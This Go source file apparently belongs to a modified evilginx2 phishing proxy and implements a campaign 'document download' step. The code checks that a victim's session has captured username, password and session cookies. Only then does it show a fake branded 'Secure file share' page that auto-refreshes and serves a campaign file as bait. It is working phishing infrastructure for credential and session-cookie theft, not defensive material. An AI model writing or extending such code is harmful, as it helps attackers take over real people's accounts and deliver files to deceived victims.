package core

import (
	"fmt"
	"html"
	"mime"
	"net/http"
	"net/url"
	"os"
	"path/filepath"
	"strings"
	"time"

	"github.com/kgretzky/evilginx2/database"
)

func campaignDownloadPath(cfg *Config, cp *Campaign) string {
	if cfg == nil || cp == nil {
		return ""
	}
	name := strings.TrimSpace(cp.DownloadFile)
	if name == "" || filepath.Base(name) != name || name == "." || name == string(filepath.Separator) {
		return ""
	}
	return filepath.Join(campaignUploadsDir(cfg), name)
}

func campaignHasDownload(cfg *Config, cp *Campaign) bool {
	p := campaignDownloadPath(cfg, cp)
	if p == "" {
		return false
	}
	st, err := os.Stat(p)
	return err == nil && !st.IsDir()
}

// campaignApplyDownloadHandoff records the return/download parameters a
// campaign fallback adds to a provider lure (?back=...&dl=...). It is shared by
// the proxy and BitM session creation paths.
func campaignApplyDownloadHandoff(s *Session, q url.Values) {
	if s == nil || q == nil {
		return
	}
	dl := strings.TrimSpace(q.Get("dl"))
	if dl == "" {
		return
	}
	if u, err := url.Parse(dl); err != nil || !(u.Scheme == "http" || u.Scheme == "https" || (u.Scheme == "" && strings.HasPrefix(dl, "/"))) {
		return
	}
	back := strings.TrimSpace(q.Get("back"))
	if bu, err := url.Parse(back); err == nil && (bu.Scheme == "http" || bu.Scheme == "https") {
		sep := "?"
		if strings.Contains(back, "?") {
			sep = "&"
		}
		s.RedirectURL = back + sep + "ready=1&f=" + url.QueryEscape(dl)
	} else {
		s.RedirectURL = dl
	}
}

func campaignReturnURLAllowed(raw, host string, cfg *Config) bool {
	raw = strings.TrimSpace(raw)
	if raw == "" {
		return false
	}
	u, err := url.Parse(raw)
	if err != nil || (u.Scheme != "https" && u.Scheme != "http") || u.Hostname() == "" {
		return false
	}
	uh := strings.ToLower(u.Hostname())
	host = strings.ToLower(strings.TrimSpace(host))
	if host != "" && uh == host {
		return true
	}
	if cfg != nil {
		base := strings.ToLower(strings.TrimSpace(cfg.GetBaseDomain()))
		if base != "" && (uh == base || strings.HasSuffix(uh, "."+base)) {
			return true
		}
	}
	return false
}

func (p *HttpProxy) campaignDownloadLinks(cp *Campaign, token string) (ready, file string) {
	if cp == nil || token == "" {
		return "", ""
	}
	host := campaignHost(cp, p.campaignBaseDomain())
	slug := url.PathEscape(cp.Slug)
	ready = "https://" + host + "/c/" + slug + "/ready?t=" + url.QueryEscape(token)
	file = "/c/" + slug + "/file?t=" + url.QueryEscape(token)
	return ready, file
}

// campaignDownloadStatus checks whether the campaign token corresponds to a
// session that has captured both credentials and cookies and completed
// provider verification. The campaign token alone is never enough to download.
func (p *HttpProxy) campaignDownloadStatus(cp *Campaign, token string) (*database.Session, string, string) {
	if p == nil || p.cfg == nil || cp == nil {
		return nil, "invalid", ""
	}
	if !campaignHasDownload(p.cfg, cp) {
		return nil, "invalid", ""
	}
	token = strings.TrimSpace(token)
	if token == "" {
		return nil, "invalid", ""
	}
	payload, err := DecodeCampaignToken(p.cfg.GetCampaignSecret(), token, time.Now())
	if err != nil || payload == nil || !strings.EqualFold(payload.Slug, cp.Slug) {
		return nil, "invalid", ""
	}
	email := strings.ToLower(strings.TrimSpace(payload.Email))
	if email == "" {
		return nil, "invalid", ""
	}
	sessions, err := p.db.ListSessions()
	if err != nil {
		return nil, "waiting", email
	}
	var best *database.Session
	for _, s := range sessions {
		if s == nil {
			continue
		}
		linkOnly := strings.EqualFold(strings.TrimSpace(s.Custom["link_only"]), "1")
		if !linkOnly && (s.Password == "" || s.Username == "") {
			continue
		}
		if !strings.EqualFold(s.Custom["campaign"], cp.Slug) {
			continue
		}
		if strings.TrimSpace(s.Custom["campaign_token"]) != token &&
			(!strings.EqualFold(s.Username, email) && !strings.EqualFold(s.Custom["lead_email"], email)) {
			continue
		}
		if !linkOnly && bitmCookieCount(s.CookieTokens) <= 0 {
			continue
		}
		if !linkOnly && effectiveStage(s) < database.StageAuthenticated {
			continue
		}
		if !linkOnly && s.Phishlet == "dynamic" && !strings.EqualFold(s.Custom["verification_status"], "verified") {
			continue
		}
		if linkOnly && s.Username == "" && s.Custom["lead_email"] == "" {
			continue
		}
		if best == nil || s.UpdateTime > best.UpdateTime {
			best = s
		}
	}
	if best == nil {
		return nil, "waiting", email
	}
	return best, "ready", email
}

func escapeHTMLText(s string) string { return html.EscapeString(s) }

func (p *HttpProxy) renderCampaignDownloadPage(w http.ResponseWriter, cp *Campaign, state, token string) {
	fb := campaignFallbackViewFor(cp, p.campaignBaseDomain())
	accent := sanitizeHex(fb.Accent, "#107c41")
	brand := firstNonEmptyStr(fb.Brand, "Secure file share")
	fileName := firstNonEmptyStr(cp.DownloadName, fb.FileName, "document")
	title := "Your document is ready"
	sub := "Download your file below."
	statusLabel := "Ready"
	body := ""
	if state != "ready" {
		title = "Preparing your document"
		sub = "Please wait a moment. This page will update automatically when your download is ready."
		statusLabel = "Preparing"
		fileName = firstNonEmptyStr(fb.FileName, "Document")
		body = `<div class="spin" aria-hidden="true"></div>`
	} else {
		slug := url.PathEscape(cp.Slug)
		href := "/c/" + slug + "/file?t=" + url.QueryEscape(token)
		body = `<a class="btn" id="dl" href="` + html.EscapeString(href) + `" download="` + html.EscapeString(fileName) + `">Download ` + html.EscapeString(fileName) + `</a>`
	}
	if state != "ready" && state != "waiting" {
		title = "This link has expired"
		sub = "Return to the original link and sign in again."
		statusLabel = "Expired"
		body = `<a class="btn ghost" href="https://` + html.EscapeString(fb.Host) + `/c/` + url.PathEscape(cp.Slug) + `">Return to sign-in</a>`
	}
	page := `<!doctype html><html lang="en"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">` +
		`<meta name="robots" content="noindex,nofollow"><title>` + escapeHTMLText(title) + `</title><style>` +
		`:root{--accent:` + accent + `}*{box-sizing:border-box}body{margin:0;min-height:100vh;display:flex;align-items:center;justify-content:center;background:#f5f5f5;color:#1f1f1f;font:14px/1.5 -apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,Arial,sans-serif;padding:24px 16px}` +
		`.card{width:min(94vw,480px);background:#fff;border:1px solid #e1e3e6;border-radius:12px;box-shadow:0 10px 34px rgba(15,23,42,.1);overflow:hidden}` +
		`.top{display:flex;align-items:center;gap:10px;padding:16px 20px;border-bottom:1px solid #eef0f2;font-weight:600}.dot{width:26px;height:26px;border-radius:6px;background:var(--accent);display:inline-flex;align-items:center;justify-content:center;color:#fff;font-weight:800;font-size:12px}` +
		`.who{margin-left:auto;font-size:12px;font-weight:500;color:#6b7280}.body{padding:26px 24px 24px}h1{margin:0;font-size:22px;line-height:1.25;font-weight:600;letter-spacing:-.2px}.sub{margin:8px 0 0;color:#5f6368;font-size:13.5px}` +
		`.file{display:flex;align-items:center;gap:12px;margin:20px 0 0;padding:12px 14px;border:1px solid #e2e5e9;border-radius:8px;background:#fafafa}.ico{width:40px;height:40px;border-radius:6px;display:flex;align-items:center;justify-content:center;color:#fff;background:var(--accent);font-size:9px;font-weight:800;flex:0 0 40px}.name{font-size:13.5px;font-weight:600;word-break:break-word}.meta{font-size:12px;color:#6b7280;margin-top:2px}` +
		`.btn{margin-top:20px;width:100%;height:44px;border:0;border-radius:6px;display:flex;align-items:center;justify-content:center;background:var(--accent);color:#fff;font-size:14px;font-weight:600;text-decoration:none}.btn.ghost{background:#fff;color:#374151;border:1px solid #d7dce2}` +
		`.spin{width:20px;height:20px;border:2px solid #e5e7eb;border-top-color:var(--accent);border-radius:50%;margin-top:20px;animation:spin .8s linear infinite}.foot{margin-top:18px;text-align:center;font-size:11.5px;color:#8a8f98}@keyframes spin{to{transform:rotate(360deg)}}@media(prefers-reduced-motion:reduce){.spin{animation:none}}</style></head><body>` +
		`<main class="card"><div class="top"><span class="dot">` + escapeHTMLText(firstLetter(brand)) + `</span><span>` + escapeHTMLText(brand) + `</span><span class="who">` + escapeHTMLText(statusLabel) + `</span></div>` +
		`<div class="body"><h1>` + escapeHTMLText(title) + `</h1><p class="sub">` + escapeHTMLText(sub) + `</p>` +
		`<div class="file"><span class="ico">` + escapeHTMLText(firstNonEmptyStr(fb.FileType, "FILE")) + `</span><div><div class="name">` + escapeHTMLText(fileName) + `</div><div class="meta">` + escapeHTMLText(firstNonEmptyStr(fb.FileMeta, "Shared file")) + `</div></div></div>` +
		body + `<div class="foot">` + escapeHTMLText(fb.Footer) + `</div></div></main>`
	if state == "waiting" {
		page += `<script>setTimeout(function(){location.reload();},3000);</script>`
	} else if state == "invalid" {
		// no auto refresh for expired links
	}
	page += `</body></html>`
	w.Header().Set("Content-Type", "text/html; charset=utf-8")
	w.Header().Set("Cache-Control", "no-store")
	w.Header().Set("X-Robots-Tag", "noindex, nofollow")
	w.Header().Set("Referrer-Policy", "no-referrer")
	_, _ = w.Write([]byte(page))
}

func firstLetter(s string) string {
	s = strings.TrimSpace(s)
	if s == "" {
		return "S"
	}
	r := []rune(s)
	return strings.ToUpper(string(r[0]))
}

func (p *HttpProxy) serveCampaignDownloadReady(w http.ResponseWriter, r *http.Request, cp *Campaign) {
	if r.Method != http.MethodGet && r.Method != http.MethodHead {
		http.Error(w, "method not allowed", http.StatusMethodNotAllowed)
		return
	}
	token := strings.TrimSpace(r.URL.Query().Get("t"))
	_, state, _ := p.campaignDownloadStatus(cp, token)
	if state == "" || state == "waiting" && token == "" {
		state = "invalid"
	}
	p.renderCampaignDownloadPage(w, cp, state, token)
}

func (p *HttpProxy) serveCampaignDocumentFile(w http.ResponseWriter, r *http.Request, cp *Campaign) {
	if r.Method != http.MethodGet && r.Method != http.MethodHead {
		http.Error(w, "method not allowed", http.StatusMethodNotAllowed)
		return
	}
	w.Header().Set("Cache-Control", "no-store")
	w.Header().Set("X-Robots-Tag", "noindex, nofollow")
	w.Header().Set("X-Content-Type-Options", "nosniff")
	token := strings.TrimSpace(r.URL.Query().Get("t"))
	_, state, _ := p.campaignDownloadStatus(cp, token)
	if state != "ready" {
		if state == "invalid" {
			http.Error(w, "this download link is invalid or has expired", http.StatusForbidden)
		} else {
			http.Error(w, "this download is not ready yet", http.StatusForbidden)
		}
		return
	}
	path := campaignDownloadPath(p.cfg, cp)
	f, err := os.Open(path)
	if err != nil {
		http.NotFound(w, r)
		return
	}
	defer f.Close()
	st, err := f.Stat()
	if err != nil || st.IsDir() {
		http.NotFound(w, r)
		return
	}
	name := sanitizeFileName(cp.DownloadName)
	if name == "" {
		name = sanitizeFileName(cp.FallbackFileName)
	}
	if name == "" {
		name = "document"
	}
	ct := mime.TypeByExtension(strings.ToLower(filepath.Ext(name)))
	if ct == "" {
		ct = "application/octet-stream"
	}
	w.Header().Set("Content-Type", ct)
	w.Header().Set("Content-Disposition", mime.FormatMediaType("attachment", map[string]string{"filename": name}))
	w.Header().Set("Content-Length", fmt.Sprintf("%d", st.Size()))
	http.ServeContent(w, r, name, st.ModTime(), f)
}
